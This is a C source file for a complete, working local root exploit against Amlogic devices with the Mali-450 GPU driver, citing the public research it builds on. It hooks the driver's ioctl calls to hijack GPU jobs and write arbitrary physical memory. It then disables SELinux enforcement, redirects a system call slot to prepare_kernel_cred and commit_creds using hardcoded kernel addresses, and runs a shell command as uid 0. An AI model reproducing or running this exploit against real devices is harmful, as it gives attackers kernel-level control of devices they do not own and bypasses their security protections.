/*
 * eva_root - turn the proven Mali-450 physical write primitive into uid 0.
 *
 * Modes:
 *   selftest       allocate an ION page, write a word into it with the GPU
 *                  write-back hijack, verify from the CPU. Must pass first.
 *   pwn [cmd]      selinux_enforcing := 0, then root through sys_call_table[399]
 *                  and exec [cmd] as uid 0.
 *
 * Write : MEM_BIND target page at WR_VA, hijack the driver's PP job, set
 *         wb0[1] = WR_VA + off and the clear colour registers, 1x1 glClear.
 *
 * Provenance. The technique is public; every link below is pinned to a commit.
 * What this file inherits is cited at the point of use, and what is ours is
 * listed at the end of this block.
 *
 *   Root cause (Amlogic compiled the physical-range check out of the Utgard
 *   driver, so MEM_BIND accepts any physical address):
 *     https://android.googlesource.com/kernel/amlogic-tv-modules/mali-driver/+/7c6e2c22d0cb0e39e969e39bdc0398a2c2f205d9/utgard/r6p1/common/mali_mem_validation.c
 *     https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/README.md#L136-L165
 *
 *   Original public research (external-memory map + PP write-back):
 *     https://github.com/lr-m/RIPMaliUtgard/commit/4dec3d8783c30864a4fdc8ad1620598236bce8c4
 *
 *   PP write-back descriptor fields (job+168 kind, +172 destination, +176 format):
 *     https://github.com/Yeuoly/mitv4-utgard-lpe/blob/41b84f7c67baed12a397f45f05ef31289ca299a0/src/gpu_arb_write.c#L169-L171
 *     https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/src/gpwrite.c#L185-L187
 *
 *   Cache coherency (a GPU DMA write is invisible until the CPU line is evicted):
 *     https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/README.md#L233-L249
 *
 *   Unused sys_call_table slot -> kernel function call -> uid 0:
 *     https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/README.md#L255-L273
 *     https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/README.md#L361-L364
 *
 * Not from upstream, this repo only:
 *   - the write delivery: patching the driver's own in-flight PP job from an
 *     ioctl() interposer, instead of building and submitting a job;
 *   - every address below (they are for one firmware build of one device).
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>
#include <EGL/egl.h>
#include <GLES2/gl2.h>


#define MK(d, m, nr, sz) ((unsigned long)(((d) << 30) | ((sz) << 16) | ((m) << 8) | (nr)))
#define ION_ALLOC  MK(3, 'I', 0, 20)
#define ION_SHARE  MK(3, 'I', 4, 8)
#define ION_CUSTOM MK(3, 'I', 6, 8)
#define IOC_PP_AND_GP 0xc0188404u
/* MEM_BIND with the external backend takes any physical address: the range
 * check in mali_mem_validation_check() is compiled out (the "#if 0" at line 49
 * of the Amlogic file linked in the header), so the page lands in the GPU page
 * directory unchecked.
 *   https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/src/gpwrite.c#L90-L100 */
#define IOC_MEM_BIND  0xc0288302u
#define BIND_EXTERNAL (1u << 11)
#define ARM_NR_CACHEFLUSH 0x0f0002
#define WR_VA  0x30000000u          /* write window */
/* PP job word offsets. WB0(0) = job+168 = write-back kind (2), WB0(1) = job+172
 * = destination GPU VA: the same two fields upstream fills in on a job it built
 * itself, where +176 selects the burst width (upstream measured 128 bytes for
 * format 0x06). The hijacked job keeps the driver's own format, so this write
 * is 4 bytes at an 8-byte-aligned address, not a 128-byte burst.
 *   https://github.com/Yeuoly/mitv4-utgard-lpe/blob/41b84f7c67baed12a397f45f05ef31289ca299a0/src/gpu_arb_write.c#L169-L171
 *   https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/src/gpwrite.c#L185-L187
 *   https://github.com/lr-m/RIPMaliUtgard/blob/1f55bfae18d730ba3de032392a6d9e190ff01455/kort_sony_xperia_e4.c#L328-L330 */
#define FR(i)   (5 + (i))
#define WB0(i)  (42 + (i))

/* the frame/clear registers carry the colour with bytes 0 and 2 swapped */
#define ENC(w) (((w) & 0xFF00FF00u) | (((w) & 0x00FF0000u) >> 16) | (((w) & 0xFFu) << 16))

static void *(*real_mmap)(void *, size_t, int, int, int, off_t);
static int (*real_ioctl)(int, int, ...);

#define NMAP 256
static struct { uint32_t gpu_va; void *cpu; size_t len; int fd; } gm[NMAP];
static int ngm;
static void *lookup(uint32_t va) {
    for (int i = ngm - 1; i >= 0; i--)
        if (va >= gm[i].gpu_va && (uint64_t)(va - gm[i].gpu_va) < gm[i].len)
            return (char *)gm[i].cpu + (va - gm[i].gpu_va);
    return NULL;
}
void *mmap(void *a, size_t l, int p, int f, int fd, off_t o) {
    if (!real_mmap) real_mmap = dlsym(RTLD_NEXT, "mmap");
    void *r = real_mmap(a, l, p, f, fd, o);
    if (r != MAP_FAILED && fd > 2 && ngm < NMAP) {
        gm[ngm].gpu_va = (uint32_t)o; gm[ngm].cpu = r; gm[ngm].len = l; gm[ngm].fd = fd; ngm++;
    }
    return r;
}

static int hijack_write, write_done;
static uint32_t wr_va, wr_word;

static void dcache_flush(void *p, size_t n) { syscall(ARM_NR_CACHEFLUSH, (long)p, (long)p + n, 1); }

int ioctl(int fd, int req_i, ...) {
    unsigned long req = (unsigned long)(unsigned int)req_i;
    va_list ap; va_start(ap, req_i);
    void *arg = va_arg(ap, void *);
    va_end(ap);
    if (!real_ioctl) real_ioctl = dlsym(RTLD_NEXT, "ioctl");
    if (req == IOC_PP_AND_GP && arg) {
        uint64_t *a = (uint64_t *)arg;
        if (a[2]) {
            uint32_t *j = (uint32_t *)(uintptr_t)a[2];
            uint32_t rsw_va = j[FR(1)];
            uint32_t *rsw = rsw_va ? lookup(rsw_va) : NULL;
            if (rsw && rsw[9]) {
                if (hijack_write && !write_done) {
                    if (j[WB0(0)] == 2) {
                        j[WB0(1)] = wr_va;
                        for (int i = 6; i <= 9; i++) j[FR(i)] = wr_word;
                        write_done = 1;
                    }
                }
            }
        }
    }
    return real_ioctl(fd, req_i, arg);
}

static int mali_fd(void) {
    DIR *d = opendir("/proc/self/fd"); if (!d) return -1;
    struct dirent *e; int fd = -1;
    while ((e = readdir(d))) {
        char lp[64], tgt[128];
        snprintf(lp, sizeof lp, "/proc/self/fd/%s", e->d_name);
        ssize_t k = readlink(lp, tgt, sizeof tgt - 1);
        if (k > 0) tgt[k] = 0;
        if (k > 0 && !strcmp(tgt, "/dev/mali")) { fd = atoi(e->d_name); break; }
    }
    closedir(d);
    return fd;
}

static int bind_phys(int mfd, uint32_t phys, uint32_t va, uint32_t size) {
    struct { uint64_t ctx; uint32_t vaddr, size, flags, padding;
             union { struct { uint32_t phys_addr, rights, flags; } ext; uint8_t raw[12]; } u;
             uint32_t tail; } b;
    memset(&b, 0, sizeof b);
    b.vaddr = va; b.size = size; b.flags = BIND_EXTERNAL; b.u.ext.phys_addr = phys;
    if (ioctl(mfd, IOC_MEM_BIND, &b) != 0) {
        printf("[bind] phys %08x -> va %08x size %u failed: %s\n", phys, va, size, strerror(errno));
        return -1;
    }
    return 0;
}

/* ---------- GPU write ---------- */
static int write_word(int mfd, uint32_t phys, uint32_t word) {
    static uint32_t nslot;                      /* a fresh bind VA per write */
    uint32_t page = phys & ~0xFFFu, off = phys & 0xFFFu;
    uint32_t va = WR_VA + (nslot++ % 24) * 0x1000;
    if (bind_phys(mfd, page, va, 0x1000)) { printf("[wr] bind failed\n"); return -1; }
    off &= ~7u;                                /* the engine writes 8-byte aligned */
    wr_va = va + off; wr_word = ENC(word); write_done = 0; hijack_write = 1;
    glScissor(0, 0, 1, 1);
    glClear(GL_COLOR_BUFFER_BIT);
    glFinish();
    hijack_write = 0;
    printf("[wr] phys %08x := %08x via %08x done=%d\n", phys, word, va, write_done);
    return write_done ? 0 : -2;
}

/* evict stale CPU cache lines (L1/L2) so GPU writes become visible.
 * sys_call_table is read on every syscall and selinux_enforcing on every
 * permission check, so both stay hot and a GPU (DMA) write to them is invisible
 * until the line is evicted; walking a few MB forces the reload from DRAM.
 *   https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/README.md#L233-L249
 *   https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/src/gpwrite.c#L219-L222 */
static void cache_evict(void) {
    size_t n = 4u << 20;      /* L2 is far smaller; 32 MB was destabilising the box */
    volatile char *p = mmap(NULL, n, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) return;
    for (size_t i = 0; i < n; i += 64) p[i] = (char)(p[i] + 1);
    for (size_t i = 0; i < n; i += 64) (void)p[i];
    munmap((void *)p, n);
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    alarm(900);
    const char *mode = argc > 1 ? argv[1] : "selftest";

    EGLDisplay dpy = eglGetDisplay(EGL_DEFAULT_DISPLAY); EGLint maj, min;
    if (!eglInitialize(dpy, &maj, &min)) { printf("eglInitialize FAIL\n"); return 1; }
    EGLint ca[] = { EGL_SURFACE_TYPE, EGL_PBUFFER_BIT, EGL_RENDERABLE_TYPE, EGL_OPENGL_ES2_BIT,
                    EGL_RED_SIZE, 8, EGL_GREEN_SIZE, 8, EGL_BLUE_SIZE, 8, EGL_ALPHA_SIZE, 8, EGL_NONE };
    EGLConfig cfg; EGLint n = 0;
    eglChooseConfig(dpy, ca, &cfg, 1, &n);
    EGLint pbw[] = { EGL_WIDTH, 1, EGL_HEIGHT, 1, EGL_NONE };
    EGLSurface sfc = eglCreatePbufferSurface(dpy, cfg, pbw);
    EGLint xa[] = { EGL_CONTEXT_CLIENT_VERSION, 2, EGL_NONE };
    EGLContext ctx = eglCreateContext(dpy, cfg, EGL_NO_CONTEXT, xa);
    if (!sfc || !eglMakeCurrent(dpy, sfc, sfc, ctx)) {
        printf("EGL setup FAIL (sfc=%p err=0x%04x)\n", (void *)sfc, eglGetError());
        return 1;
    }
    glViewport(0, 0, 1, 1);
    glEnable(GL_SCISSOR_TEST);
    glScissor(0, 0, 1, 1);
    glClearColor(0.1f, 0.2f, 0.3f, 1.0f);
    glClear(GL_COLOR_BUFFER_BIT);              /* warm-up: one real PP job */
    glFinish();

    int mfd = mali_fd();
    if (mfd < 0) { printf("no driver mali fd\n"); return 1; }
    printf("[setup] mali fd=%d, write surface 1x1\n", mfd);

    if (!strcmp(mode, "selftest")) {
        /* own the target: an ION page whose contents the CPU can check */
        int ifd = open("/dev/ion", O_RDWR);
        struct { uint32_t len, align, heap_id_mask, flags; int handle; } a;
        struct { int handle, fd; } sh;
        memset(&a, 0, sizeof a); a.len = 0x1000; a.align = 0x1000; a.heap_id_mask = 0xffffffffu; a.handle = -1;
        if (ioctl(ifd, ION_ALLOC, &a)) { printf("ion alloc FAIL %s\n", strerror(errno)); return 1; }
        memset(&sh, 0, sizeof sh); sh.handle = a.handle; sh.fd = -1;
        ioctl(ifd, ION_SHARE, &sh);
        uint32_t *pg = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, sh.fd, 0);
        if (pg == MAP_FAILED) { printf("ion mmap FAIL\n"); return 1; }
        uint32_t sc[4] = { (uint32_t)sh.fd, 0, 0, 0 };
        struct { uint32_t cmd; unsigned long arg; } cd = { 8, (unsigned long)sc };
        ioctl(ifd, ION_CUSTOM, &cd);
        uint32_t phys = sc[1];
        printf("[selftest] ion page phys=%08x cpu=%p\n", phys, (void *)pg);

        uint32_t before[4] = { 0xAAAAAAAAu, 0xBBBBBBBBu, 0xCCCCCCCCu, 0xDDDDDDDDu };
        memcpy(pg, before, 16);
        dcache_flush(pg, 0x1000);
        uint32_t want = 0x11223344u;
        int r = write_word(mfd, phys, want);
        printf("[selftest] write r=%d (0 ok, -2 no job hijacked)\n", r);
        usleep(200000);
        dcache_flush(pg, 0x1000);
        printf("[selftest] word0: got %08x want %08x   (ENC(want)=%08x)\n", pg[0], want, ENC(want));
        printf("[selftest] neighbours: %08x %08x %08x\n", pg[1], pg[2], pg[3]);
        int ok = (pg[0] == want);
        printf("%s\n", ok ? ">>> WRITE PRIMITIVE PROVEN in this binary" : ">>> WRITE NOT CONFIRMED");
        return ok ? 0 : 5;
    }

    if (!strcmp(mode, "pwn")) {
        /* Reliable root, 4 GPU writes:
           unused sys_call_table slot -> prepare_kernel_cred -> commit_creds
           (upstream's alternative to the core_pattern route, same order):
             https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/README.md#L255-L273
             https://github.com/wuying2021/mibox3s-utgard-lpe/blob/98b98e4d9bb1a3b5099c8522d24021696ce3e82e/README.md#L361-L364
           1. selinux_enforcing := 0
           2. sys_call_table[399] := prepare_kernel_cred
           3. syscall(399, 0) -> a fresh cred
           4. sys_call_table[399] := commit_creds; syscall(399, cred)
           A fresh cred avoids draining init_cred's refcount, which used to
           panic the kernel after ~4 runs per boot. */
        const uint32_t selinux_enforcing = 0x018eb0d8u;
        const uint32_t slot = 0x00308ec0u;   /* &sys_call_table[399] */
        const uint32_t pkc  = 0xc034e308u;   /* prepare_kernel_cred */
        const uint32_t cc   = 0xc034dca8u;   /* commit_creds        */
        printf("[pwn] selinux_enforcing := 0\n");
        if (write_word(mfd, selinux_enforcing, 0)) { printf("[pwn] selinux write failed\n"); return 6; }
        cache_evict();
        printf("[pwn] slot := prepare_kernel_cred\n");
        if (write_word(mfd, slot, pkc)) { printf("[pwn] slot write failed\n"); return 6; }
        cache_evict();
        uint32_t cred = (uint32_t)syscall(399, 0);
        if (cred < 0xc0000000u) { printf("[pwn] prepare_kernel_cred failed: %08x\n", cred); return 7; }
        printf("[pwn] cred=%08x\n", cred);
        /* No refcount pin: prepare_kernel_cred() allocates its own SELinux blob
           (security_prepare_creds), so freeing this cred later is safe. Pinning
           usage makes __put_cred() hit BUG_ON(usage != 0) via the RCU path. */
        printf("[pwn] slot := commit_creds\n");
        if (write_word(mfd, slot, cc)) { printf("[pwn] slot write failed\n"); return 6; }
        cache_evict();
        syscall(399, (long)cred);
        if (getuid() != 0) { printf("[pwn] not root: uid=%d\n", getuid()); return 7; }
        printf(">>> ROOT uid=%d euid=%d\n", getuid(), geteuid());
        if (argc > 2) execl("/system/bin/sh", "sh", "-c", argv[2], (char *)0);
        return 0;
    }

    printf("usage: %s selftest|pwn [cmd]\n", argv[0]);
    return 1;
}
